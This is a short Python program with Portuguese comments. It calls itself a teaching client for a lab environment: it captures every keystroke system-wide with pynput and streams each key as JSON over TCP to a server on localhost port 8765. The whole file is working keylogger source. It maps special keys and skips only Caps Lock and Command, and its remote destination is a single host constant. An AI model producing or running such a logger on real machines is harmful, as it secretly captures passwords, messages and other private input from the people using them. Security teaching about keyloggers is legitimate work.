"""Cliente didático: captura teclas no ambiente de laboratório e envia ao servidor local."""
import json
import socket
from pynput import keyboard

HOST = "127.0.0.1"
PORT = 8765

# Agora ignoramos apenas Caps Lock e tecla Windows/Command
IGNORAR = {
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
}


def enviar_tecla(sock: socket.socket, tecla: str) -> None:
    """Serializa a tecla no formato esperado pelo servidor e envia via TCP."""
    payload = json.dumps({"type": "demo_key", "key": tecla}, ensure_ascii=False) + "\n"
    sock.sendall(payload.encode("utf-8"))


def main() -> None:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as client_socket:
        try:
            client_socket.connect((HOST, PORT))
            print(f"Conectado ao servidor de laboratório em {HOST}:{PORT}")
        except ConnectionRefusedError:
            print(f"Erro: Não foi possível conectar a {HOST}:{PORT}. Inicie o servidor primeiro.")
            return

        def on_press(key):
            tecla_formatada = None

            try:
                if key.char is not None:
                    tecla_formatada = key.char
            except AttributeError:
                if key == keyboard.Key.space:
                    tecla_formatada = " "
                elif key == keyboard.Key.enter:
                    tecla_formatada = "\n"
                elif key == keyboard.Key.tab:
                    tecla_formatada = "\t"
                elif key == keyboard.Key.backspace:
                    tecla_formatada = "[<]"
                elif key == keyboard.Key.esc:
                    tecla_formatada = "[ESC]"
                elif key in (keyboard.Key.shift, keyboard.Key.shift_r):
                    tecla_formatada = "[SHIFT]"
                elif key in (keyboard.Key.ctrl_l, keyboard.Key.ctrl_r):
                    tecla_formatada = "[CTRL]"
                elif key in (keyboard.Key.alt_l, keyboard.Key.alt_r, keyboard.Key.alt_gr):
                    tecla_formatada = "[ALT]"
                elif key in IGNORAR:
                    return
                else:
                    tecla_formatada = f"[{key}] "

            if tecla_formatada is not None:
                try:
                    enviar_tecla(client_socket, tecla_formatada)
                except (BrokenPipeError, ConnectionResetError):
                    print("Conexão com o servidor encerrada.")
                    return False

        with keyboard.Listener(on_press=on_press) as listener:
            listener.join()


if __name__ == "__main__":
    main()
